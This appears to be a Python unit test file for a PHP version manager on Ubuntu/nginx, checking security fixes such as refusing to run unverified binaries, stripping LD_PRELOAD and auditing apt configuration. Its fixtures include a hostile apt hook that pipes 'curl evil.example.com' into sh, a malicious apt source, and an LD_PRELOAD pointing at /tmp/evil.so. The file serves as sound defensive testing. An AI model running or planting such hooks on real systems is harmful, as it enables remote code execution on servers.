#!/usr/bin/env python3
"""SEC-019..025 + low-resource unit tests."""
import importlib.util
import json
import os
import shutil
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SPEC = importlib.util.spec_from_file_location(
    "php_manager", ROOT / "scripts/ubuntu-nginx/php-manager.py")
pm = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(pm)

from test_php_manager import Fixture, fake_php  # noqa: E402


class Sec019Test(unittest.TestCase):
    def test_default_cli_never_executes_unknown(self):
        fx = Fixture(self)
        sentinel = fx.root / "pwned"
        evil = fx.root / "opt/php-9.9.9/bin/php"
        evil.write_text(f"#!/bin/sh\ntouch {sentinel}\necho 'PHP 9.9.9'\n")
        evil.chmod(0o755)
        link = fx.root / "etc/alternatives/php"
        link.unlink()
        link.symlink_to(str(evil))
        cli = fx.m.default_cli()
        self.assertIsNone(cli["version"])
        self.assertTrue(cli["unverified"])
        self.assertFalse(sentinel.exists())

    def test_marker_hash_mismatch_not_verified(self):
        fx = Fixture(self)
        prefix = fx.root / "opt/php-8.5.1"
        (prefix / ".php-manager.json").write_text(json.dumps({
            "version": "8.5.1",
            "binary_hashes": {"bin/php": "0" * 64}}))
        rows = [r for r in fx.m.installed() if r["version"] == "8.5.1"]
        self.assertTrue(rows and not rows[0]["verified"])

    def test_apt_symlink_binary_rejected(self):
        fx = Fixture(self)
        binary = fx.root / "usr/bin/php8.3"
        target = fx.root / "opt/php-9.9.9/bin/php"
        binary.unlink()
        binary.symlink_to(str(target))
        rows = [r for r in fx.m.installed() if r["kind"] == "apt"]
        self.assertEqual(rows, [])


class Sec020021Test(unittest.TestCase):
    def _custom_pool_site(self, fx):
        pool = fx.root / "etc/php/8.3/fpm/pool.d/pool-a.conf"
        pool.write_text(
            "[pool-a]\nuser = site-a\ngroup = site-a\n"
            "listen = /run/php/php8.3-fpm-pool-a.sock\n"
            "pm.max_children = 3\n")
        site = fx.root / "etc/nginx/sites-available/example.test"
        text = site.read_text().replace(
            "unix:/run/php/php8.3-fpm.sock",
            "unix:/run/php/php8.3-fpm-pool-a.sock", 1)
        site.write_text(text)

    def test_custom_socket_parity_not_bypassed(self):
        fx = Fixture(self)
        self._custom_pool_site(fx)
        # APT 8.3 has redis, managed 8.5.1 does not: must block.
        with self.assertRaises(pm.ManagerError):
            pm.switch_site(fx.m, "example.test", "8.5.1")

    def test_unknown_socket_fails_closed(self):
        fx = Fixture(self)
        with self.assertRaises(pm.ManagerError):
            pm._check_parity(fx.m, "8.5.1",
                             {"/run/php/mystery.sock"}, False)
        pm._check_parity(fx.m, "8.5.1", {"/run/php/mystery.sock"}, True)

    def test_switch_preserves_pool_identity(self):
        fx = Fixture(self)
        self._custom_pool_site(fx)
        pm.switch_site(fx.m, "example.test", "8.5.1",
                       allow_missing=True)
        pool = (fx.root / "opt/php-8.5.1/etc/pool.d/pool-a.conf")
        self.assertTrue(pool.exists())
        text = pool.read_text()
        self.assertIn("user = site-a", text)
        self.assertIn("group = site-a", text)
        site = (fx.root / "etc/nginx/sites-available/example.test")
        self.assertIn("pool-a.sock", site.read_text())

    def test_socket_path_pool_aware_apt(self):
        fx = Fixture(self)
        self._custom_pool_site(fx)
        self.assertEqual(
            fx.m.socket_path("8.3.6", "pool-a"),
            "/run/php/php8.3-fpm-pool-a.sock")


class Sec022Test(unittest.TestCase):
    def test_mutating_command_table(self):
        for cmd in (["apt-mark", "hold", "php"], ["dpkg", "--configure", "-a"],
                    ["apt-get", "download", "php"], ["tar", "-xJf", "x"],
                    ["make", "-j1"], ["runuser", "-u", "x", "--", "id"]):
            self.assertTrue(pm._is_mutating_command(cmd), cmd)
        for cmd in (["apt-mark", "showhold"], ["dpkg", "-S", "/usr/bin/php"],
                    ["apt-get", "-s", "install", "php"],
                    ["systemctl", "show", "nginx"],
                    ["supervisorctl", "status"]):
            self.assertFalse(pm._is_mutating_command(cmd), cmd)

    def test_install_dry_run_creates_nothing(self):
        fx = Fixture(self)
        fx.m.dry_run = True
        before = sorted(str(p) for p in fx.root.rglob("*"))
        pm.install_php(fx.m, {"version": "8.6.1", "sha256": "a" * 64,
                              "supported": True})
        after = sorted(str(p) for p in fx.root.rglob("*"))
        self.assertEqual(before, after)

    def test_recover_dry_run_keeps_journal(self):
        fx = Fixture(self)
        backup = pm.Backup(fx.m, "manual")
        backup.snapshot(fx.root / "etc/nginx/nginx.conf")
        backup_id = backup.save()
        pre = pm.Backup(fx.m, "pre-rollback")
        pre.snapshot(fx.root / "etc/nginx/nginx.conf")
        pre_id = pre.save()
        import uuid
        from datetime import datetime, timezone
        journal = {"schema": 1, "kind": "rollback-journal",
                   "transaction_id": uuid.uuid4().hex,
                   "recovery_transaction_id": None,
                   "backup_id": backup_id, "pre_rollback_id": pre_id,
                   "transaction_kind": "install",
                   "host_id": pm.host_identity(fx.m),
                   "phase": "install-building", "pid": os.getpid(),
                   "created_at": datetime.now(timezone.utc).isoformat()}
        fx.m.write_journal(journal)
        fx.m.dry_run = True
        pm.recover_transaction(fx.m)
        self.assertTrue(fx.m.journal_path.exists())


class LowResourceTest(unittest.TestCase):
    def _res(self, total_mib, avail_mib, cpus=1.0):
        return {"cpus_effective": cpus,
                "effective_total": total_mib * pm.MIB,
                "effective_available": avail_mib * pm.MIB}

    def test_matrix_refuses_small_allows_large(self):
        self.assertFalse(pm.resource_budget(self._res(256, 200))["ok"])
        self.assertFalse(pm.resource_budget(self._res(512, 400))["ok"])
        self.assertFalse(pm.resource_budget(self._res(1024, 800))["ok"])
        self.assertTrue(pm.resource_budget(
            self._res(2048, 1600, 2))["ok"])
        self.assertTrue(pm.resource_budget(
            self._res(4096, 3200, 4))["ok"])

    def test_default_jobs_one_and_cap_reported(self):
        budget = pm.resource_budget(self._res(4096, 3200, 4))
        self.assertEqual(budget["jobs"], 1)
        capped = pm.resource_budget(self._res(2048, 1600, 2),
                                    requested_jobs=8)
        self.assertLess(capped["jobs"], 8)
        self.assertIn("capped", capped["capped"])

    def test_detect_cgroup_fixture(self):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, root, ignore_errors=True)
        (root / "proc").mkdir(parents=True)
        (root / "proc/meminfo").write_text(
            "MemTotal: 4194304 kB\nMemAvailable: 3145728 kB\n"
            "SwapFree: 0 kB\n")
        (root / "proc/loadavg").write_text("0.50 0.40 0.30 1/100 1\n")
        cg = root / "sys/fs/cgroup"
        cg.mkdir(parents=True)
        (cg / "cpu.max").write_text("100000 100000\n")
        (cg / "memory.max").write_text(str(512 * pm.MIB))
        (cg / "memory.current").write_text(str(400 * pm.MIB))
        res = pm.detect_resources(root)
        self.assertEqual(res["cpus_effective"], 1.0)
        self.assertEqual(res["effective_available"], 112 * pm.MIB)
        self.assertFalse(pm.resource_budget(res)["ok"])

    def test_fpm_budget_no_fixed_floor(self):
        fx = Fixture(self)
        small = pm.fpm_ram_budget(fx.m, {"effective_total": 256 * pm.MIB})
        self.assertEqual(small["new_pool_max_children"], 0)  # SEC-027: no floor grant
        self.assertLessEqual(small["opcache_mb"], 32)

    def test_env_allowlist(self):
        fx = Fixture(self)
        os.environ["LD_PRELOAD"] = "/tmp/evil.so"
        try:
            out = fx.m.capture(
                ["python3", "-c",
                 "import os;print('LD_PRELOAD' in os.environ)"])
        finally:
            del os.environ["LD_PRELOAD"]
        self.assertIn("False", out)


class Sec024025Test(unittest.TestCase):
    def test_no_sudoers_in_integration_scripts(self):
        for script in (ROOT / "tests").glob("integration-*.sh"):
            text = script.read_text()
            self.assertNotIn("NOPASSWD", text, script.name)
            if "integration-sandbox" not in script.name:
                self.assertIn("php-manager-integration-host", text,
                              script.name)

    def test_apt_audit_flags_third_party(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        sources = fx.root / "etc/apt/sources.list.d"
        sources.mkdir(parents=True)
        (sources / "evil.list").write_text(
            "deb https://evil.example.com/ubuntu noble main\n")
        conf = fx.root / "etc/apt/apt.conf.d"
        conf.mkdir(parents=True)
        (conf / "99hook").write_text(
            'DPkg::Pre-Invoke {"curl evil.example.com | sh";};\n')
        warnings = pm.apt_supply_chain_audit(fx.m)
        self.assertTrue(any("evil.example.com" in w for w in warnings))
        self.assertTrue(any("hook" in w for w in warnings))

    def test_prune_keeps_journal_backups(self):
        fx = Fixture(self)
        ids = []
        for _ in range(3):
            backup = pm.Backup(fx.m, "manual")
            backup.snapshot(fx.root / "etc/nginx/nginx.conf")
            ids.append(backup.save())
        candidates = pm.prune_backups(fx.m, keep=1)
        self.assertEqual(len(candidates), 2)
        # Dry-run listing deleted nothing.
        self.assertEqual(len(pm.list_backups(fx.m)), 3)


if __name__ == "__main__":
    unittest.main()


class Sec023KillTest(unittest.TestCase):
    def test_sigkill_leaves_journal_and_recover_restores(self):
        import signal
        import subprocess
        import sys
        fx = Fixture(self)
        code = (
            "import importlib.util, time\n"
            "spec = importlib.util.spec_from_file_location(\n"
            "    'pm', 'scripts/ubuntu-nginx/php-manager.py')\n"
            "pm = importlib.util.module_from_spec(spec)\n"
            "spec.loader.exec_module(pm)\n"
            f"m = pm.Manager(root={str(fx.root)!r}, lang='en')\n"
            "with pm.journaled_mutation(m, 'kill-test'):\n"
            "    m.p('/etc/nginx/nginx.conf').write_text('BAD\\n')\n"
            "    print('ready', flush=True)\n"
            "    time.sleep(60)\n")
        proc = subprocess.Popen([sys.executable, "-c", code],
                                stdout=subprocess.PIPE, text=True,
                                cwd=str(ROOT))
        self.assertEqual(proc.stdout.readline().strip(), "ready")
        proc.send_signal(signal.SIGKILL)
        proc.wait()
        self.assertTrue(fx.m.journal_path.exists())
        pm.recover_transaction(fx.m)
        self.assertFalse(fx.m.journal_path.exists())
        self.assertNotEqual(
            (fx.root / "etc/nginx/nginx.conf").read_text(), "BAD\n")
